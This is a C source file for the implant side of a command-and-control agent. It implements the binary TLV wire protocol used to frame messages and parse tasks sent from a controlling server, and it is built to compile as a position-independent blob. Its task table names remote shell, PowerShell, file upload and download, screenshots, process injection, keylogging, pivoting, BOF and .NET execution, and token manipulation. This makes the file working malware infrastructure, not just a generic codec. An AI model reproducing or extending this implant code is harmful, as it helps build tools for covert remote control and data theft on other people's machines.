#include "wire.h"

#include "pic_alloc.h"

#include <stdint.h>
#include <string.h>

/*
 * Binary wire protocol v1 codec (implant side). Host-compilable on purpose:
 * the PIC build and the exe build share this object; the CRT shims in
 * pic_mem.c win at link time for the PIC blob. All integers on the wire are
 * little-endian; encode/decode here is byte-wise so the codec is portable.
 */

/* ------------------------------------------------------------------ */
/* little-endian primitives                                            */
/* ------------------------------------------------------------------ */

static void put_u32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)(v);
    p[1] = (uint8_t)(v >> 8);
    p[2] = (uint8_t)(v >> 16);
    p[3] = (uint8_t)(v >> 24);
}

static void put_u64(uint8_t *p, uint64_t v)
{
    put_u32(p, (uint32_t)v);
    put_u32(p + 4, (uint32_t)(v >> 32));
}

static uint32_t get_u32(const uint8_t *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) |
           ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}

static uint64_t get_u64(const uint8_t *p)
{
    return (uint64_t)get_u32(p) | ((uint64_t)get_u32(p + 4) << 32);
}

/* ------------------------------------------------------------------ */
/* writer                                                             */
/* ------------------------------------------------------------------ */

void wire_writer_init(wire_writer *w)
{
    memset(w, 0, sizeof *w);
}

/* Ensures room for `extra` more bytes, growing by doubling. Returns 0 on
 * success, -1 on OOM (buffer left untouched). */
static int wreserve(wire_writer *w, size_t extra)
{
    if (extra <= w->cap - w->len) {
        return 0;
    }
    size_t want = w->len + extra;
    size_t cap = w->cap ? w->cap : 64;
    while (cap < want) {
        if (cap > SIZE_MAX / 2) {
            cap = want;
            break;
        }
        cap *= 2;
    }
    uint8_t *buf = (uint8_t *)xrealloc(w->buf, cap);
    if (!buf) {
        return -1;
    }
    w->buf = buf;
    w->cap = cap;
    return 0;
}

int wire_put_tlv(wire_writer *w, uint8_t tag, const void *val, size_t len)
{
    if (len > 0xffffffffu) {
        return -1;
    }
    if (wreserve(w, 5 + len) != 0) {
        return -1;
    }
    w->buf[w->len++] = tag;
    put_u32(w->buf + w->len, (uint32_t)len);
    w->len += 4;
    if (len) {
        memcpy(w->buf + w->len, val, len);
        w->len += len;
    }
    return 0;
}

int wire_put_bytes(wire_writer *w, uint8_t tag, const void *val, size_t len)
{
    return wire_put_tlv(w, tag, val, len);
}

int wire_put_strn(wire_writer *w, uint8_t tag, const char *val, size_t len)
{
    return wire_put_tlv(w, tag, val, len);
}

int wire_put_str(wire_writer *w, uint8_t tag, const char *val)
{
    return wire_put_tlv(w, tag, val, val ? strlen(val) : 0);
}

int wire_put_u8(wire_writer *w, uint8_t tag, uint8_t val)
{
    return wire_put_tlv(w, tag, &val, 1);
}

int wire_put_u32(wire_writer *w, uint8_t tag, uint32_t val)
{
    uint8_t b[4];
    put_u32(b, val);
    return wire_put_tlv(w, tag, b, 4);
}

int wire_put_u64(wire_writer *w, uint8_t tag, uint64_t val)
{
    uint8_t b[8];
    put_u64(b, val);
    return wire_put_tlv(w, tag, b, 8);
}

int wire_put_i32(wire_writer *w, uint8_t tag, int32_t val)
{
    return wire_put_u32(w, tag, (uint32_t)val);
}

/* Appends pre-serialized bytes with no TLV header of their own (used to
 * re-emit a stored os_info record verbatim). */
int wire_put_raw(wire_writer *w, const void *buf, size_t len)
{
    if (!len) {
        return 0;
    }
    if (wreserve(w, len) != 0) {
        return -1;
    }
    memcpy(w->buf + w->len, buf, len);
    w->len += len;
    return 0;
}

int wire_begin(wire_writer *w, uint8_t tag)
{
    if (w->depth >= WIRE_MAX_DEPTH) {
        return -1;
    }
    if (wreserve(w, 5) != 0) {
        return -1;
    }
    w->len_field[w->depth] = w->len + 1; /* offset of the u32 length field */
    w->buf[w->len++] = tag;
    put_u32(w->buf + w->len, 0);
    w->len += 4;
    w->depth++;
    return 0;
}

int wire_end(wire_writer *w)
{
    if (w->depth <= 0) {
        return -1;
    }
    w->depth--;
    size_t m = w->len_field[w->depth];
    put_u32(w->buf + m, (uint32_t)(w->len - m - 4));
    return 0;
}

uint8_t *wire_frame(uint8_t kind, const void *body, size_t body_len,
                    size_t *out_len)
{
    if (out_len) {
        *out_len = 0;
    }
    if (body_len > 0xffffffffu) {
        return NULL;
    }
    size_t total = WIRE_HEADER_LEN + body_len;
    uint8_t *frame = (uint8_t *)xmalloc(total);
    if (!frame) {
        return NULL;
    }
    frame[0] = WIRE_MAGIC_0;
    frame[1] = WIRE_MAGIC_1;
    frame[2] = WIRE_MAGIC_2;
    frame[3] = WIRE_VERSION;
    frame[4] = kind;
    put_u32(frame + 5, (uint32_t)body_len);
    if (body_len) {
        memcpy(frame + WIRE_HEADER_LEN, body, body_len);
    }
    if (out_len) {
        *out_len = total;
    }
    return frame;
}

/* ------------------------------------------------------------------ */
/* reader                                                             */
/* ------------------------------------------------------------------ */

void wire_reader_init(wire_reader *r, const void *buf, size_t len)
{
    r->buf = (const uint8_t *)buf;
    r->len = len;
    r->pos = 0;
}

int wire_next(wire_reader *r, uint8_t *tag, const void **val, size_t *val_len)
{
    if (r->pos == r->len) {
        return 0;
    }
    if (r->len - r->pos < 5) {
        return -1;
    }
    const uint8_t *p = r->buf + r->pos;
    size_t vlen = get_u32(p + 1);
    if (vlen > r->len - r->pos - 5) {
        return -1;
    }
    if (tag) {
        *tag = p[0];
    }
    if (val) {
        *val = p + 5;
    }
    if (val_len) {
        *val_len = vlen;
    }
    r->pos += 5 + vlen;
    return 1;
}

int wire_frame_parse(const void *buf, size_t len, uint8_t *kind,
                     const void **body, size_t *body_len)
{
    const uint8_t *p = (const uint8_t *)buf;
    if (!p || len < WIRE_HEADER_LEN) {
        return -1;
    }
    if (p[0] != WIRE_MAGIC_0 || p[1] != WIRE_MAGIC_1 ||
        p[2] != WIRE_MAGIC_2) {
        return -1;
    }
    if (p[3] != WIRE_VERSION) {
        return -1;
    }
    size_t decl = get_u32(p + 5);
    if (decl != len - WIRE_HEADER_LEN) { /* strict: exact whole frame */
        return -1;
    }
    if (kind) {
        *kind = p[4];
    }
    if (body) {
        *body = p + WIRE_HEADER_LEN;
    }
    if (body_len) {
        *body_len = decl;
    }
    return 0;
}

int wire_get_u8(const void *val, size_t len, uint8_t *out)
{
    if (!val || !out || len != 1) {
        return -1;
    }
    *out = ((const uint8_t *)val)[0];
    return 0;
}

int wire_get_u32(const void *val, size_t len, uint32_t *out)
{
    if (!val || !out || len != 4) {
        return -1;
    }
    *out = get_u32((const uint8_t *)val);
    return 0;
}

int wire_get_u64(const void *val, size_t len, uint64_t *out)
{
    if (!val || !out || len != 8) {
        return -1;
    }
    *out = get_u64((const uint8_t *)val);
    return 0;
}

int wire_get_i32(const void *val, size_t len, int32_t *out)
{
    uint32_t v;
    if (wire_get_u32(val, len, &v) != 0) {
        return -1;
    }
    *out = (int32_t)v;
    return 0;
}

char *wire_dup_str(const void *val, size_t len)
{
    char *s = (char *)xmalloc(len + 1);
    if (!s) {
        return NULL;
    }
    if (len) {
        memcpy(s, val, len);
    }
    s[len] = '\0';
    return s;
}

/* ------------------------------------------------------------------ */
/* tasks                                                              */
/* ------------------------------------------------------------------ */

static const char *const k_task_names[WIRE_TASK_COUNT] = {
    "sysinfo", "shell", "powershell", "exec", "dir", "enum_dir", "type",
    "download", "upload", "ps", "privs", "cd", "screenshot", "spawn",
    "spawnas", "sleep", "kill", "inject", "killproc", "del", "keylog",
    "pivot", "bof", "dotnet", "token"
};

const char *wire_task_type_name(int type)
{
    if (type < 0 || type >= WIRE_TASK_COUNT) {
        return NULL;
    }
    return k_task_names[type];
}

static int args_append(wire_str **list, size_t *count, size_t *cap,
                       const char *data, size_t len)
{
    if (*count == *cap) {
        size_t ncap = *cap ? *cap * 2 : 4;
        wire_str *grown = (wire_str *)xrealloc(*list, ncap * sizeof *grown);
        if (!grown) {
            return -1;
        }
        *list = grown;
        *cap = ncap;
    }
    (*list)[*count].data = data;
    (*list)[*count].len = len;
    (*count)++;
    return 0;
}

int wire_task_parse(const void *rec, size_t rec_len, wire_task *out)
{
    memset(out, 0, sizeof *out);
    out->type = WIRE_TASK_INVALID;

    wire_str *args = NULL;
    size_t nargs = 0, args_cap = 0;

    wire_reader r;
    wire_reader_init(&r, rec, rec_len);

    uint8_t tag;
    const void *val;
    size_t val_len;
    int rc = 0;
    while ((rc = wire_next(&r, &tag, &val, &val_len)) > 0) {
        rc = 0; /* wire_next succeeded; below records per-tag results */
        switch (tag) {
        case WIRE_TK_TASK_ID:
            rc = wire_get_u64(val, val_len, &out->task_id);
            break;
        case WIRE_TK_TYPE: {
            uint8_t t;
            rc = wire_get_u8(val, val_len, &t);
            if (rc == 0) {
                out->type = (t < WIRE_TASK_COUNT) ? t : WIRE_TASK_INVALID;
            }
            break;
        }
        case WIRE_TK_PATH: {
            char *s = wire_dup_str(val, val_len);
            if (!s) {
                rc = -1;
                break;
            }
            xfree((void *)out->path.data); /* last-wins on repeats */
            out->path.data = s;
            out->path.len = val_len;
            break;
        }
        case WIRE_TK_ARG: {
            char *s = wire_dup_str(val, val_len);
            if (!s) {
                rc = -1;
                break;
            }
            rc = args_append(&args, &nargs, &args_cap, s, val_len);
            if (rc != 0) {
                xfree(s);
            }
            break;
        }
        case WIRE_TK_DATA: {
            void *d = xmalloc(val_len ? val_len : 1);
            if (!d) {
                rc = -1;
                break;
            }
            xfree(out->data); /* last-wins on repeats */
            if (val_len) {
                memcpy(d, val, val_len);
            }
            out->data = d;
            out->data_len = val_len;
            break;
        }
        case WIRE_TK_FLAGS:
            rc = wire_get_u32(val, val_len, &out->flags);
            break;
        case WIRE_TK_PID:
            rc = wire_get_u32(val, val_len, &out->pid);
            break;
        case WIRE_TK_SECONDS:
            rc = wire_get_u32(val, val_len, &out->seconds);
            break;
        case WIRE_TK_JITTER:
            rc = wire_get_u32(val, val_len, &out->jitter);
            break;
        case WIRE_TK_QUALITY:
            rc = wire_get_u32(val, val_len, &out->quality);
            break;
        default:
            break; /* unknown tag: skipped by length */
        }
        if (rc != 0) {
            break;
        }
    }

    if (rc != 0) { /* malformed record or OOM: zero out, free partials */
        for (size_t i = 0; i < nargs; i++) {
            xfree((void *)args[i].data);
        }
        xfree(args);
        /* The already-parsed TK_PATH / TK_DATA fields are owned by *out
         * - free them too, or every malformed record with a path/data
         * field before the bad one leaks (a large TK_DATA blob makes a
         * buggy/malicious server an implant-memory exhaust). */
        xfree((void *)out->path.data);
        xfree(out->data);
        memset(out, 0, sizeof *out);
        out->type = WIRE_TASK_INVALID;
        return -1;
    }

    out->args = args;
    out->count = nargs;
    return 0;
}

void wire_task_free(wire_task *t)
{
    if (!t) {
        return;
    }
    xfree((void *)t->path.data);
    if (t->args) {
        for (size_t i = 0; i < t->count; i++) {
            xfree((void *)t->args[i].data);
        }
        xfree(t->args);
    }
    xfree(t->data);
    memset(t, 0, sizeof *t);
    t->type = WIRE_TASK_INVALID;
}

const char *wire_arg_path(const wire_task *task, size_t count)
{
    (void)count;
    return task ? task->path.data : NULL;
}

const wire_str *wire_args_list(const wire_task *task, size_t count)
{
    (void)count;
    return task ? task->args : NULL;
}
